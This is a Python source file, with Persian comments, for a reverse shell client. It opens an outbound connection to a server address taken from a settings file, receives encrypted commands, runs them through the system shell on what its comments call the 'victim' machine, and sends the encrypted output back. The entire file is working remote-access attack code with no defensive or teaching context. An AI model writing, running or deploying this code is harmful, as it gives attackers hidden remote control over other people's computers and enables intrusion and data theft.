import socket
import subprocess
import os
import json
import sys
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from utils.encrypt import encrypt_message, decrypt_message

class ReverseShell:
    def __init__(self, server_ip, server_port):
        self.server_ip = server_ip
        self.server_port = server_port
        self.socket = None
        
    def connect(self):
        """برقراری ارتباط با سرور"""
        try:
            self.socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.socket.connect((self.server_ip, self.server_port))
            print(f"[+] Connected to {self.server_ip}:{self.server_port}")
            return True
        except Exception as e:
            print(f"[-] Connection failed: {e}")
            return False
    
    def execute_command(self, command):
        """اجرای فرمان در سیستم قربانی"""
        try:
            # جدا کردن دایرکتوری فعلی
            if command.startswith('cd '):
                new_dir = command[3:].strip()
                try:
                    os.chdir(new_dir)
                    return f"Changed directory to: {os.getcwd()}"
                except Exception as e:
                    return f"Error: {e}"
            
            # اجرای فرمان با shell
            output = subprocess.check_output(
                command, 
                shell=True, 
                stderr=subprocess.STDOUT,
                text=True
            )
            return output if output else "[+] Command executed successfully (no output)"
        except subprocess.CalledProcessError as e:
            return f"Error: {e.output}"
        except Exception as e:
            return f"Error: {str(e)}"
    
    def run(self):
        """حلقه اصلی دریافت و اجرای دستورات"""
        if not self.connect():
            return
        
        while True:
            try:
                # دریافت فرمان رمز شده از سرور
                encrypted_cmd = self.socket.recv(4096)
                if not encrypted_cmd:
                    break
                
                # رمزگشایی فرمان
                command = decrypt_message(encrypted_cmd)
                print(f"[+] Command received: {command}")
                
                # اگر دستور exit باشه، خارج می‌شیم
                if command.lower() == 'exit':
                    self.socket.send(encrypt_message("[+] Goodbye!"))
                    break
                
                # اجرای فرمان
                result = self.execute_command(command)
                
                # ارسال نتیجه رمز شده
                encrypted_result = encrypt_message(result)
                self.socket.send(encrypted_result)
                
            except Exception as e:
                print(f"[-] Error in run loop: {e}")
                break
        
        self.socket.close()

# اگر فایل مستقیم اجرا بشه
if __name__ == "__main__":
    import json
    with open('config/settings.json', 'r') as f:
        config = json.load(f)
    
    shell = ReverseShell(config['SERVER_IP'], config['SERVER_PORT'])
    shell.run()
    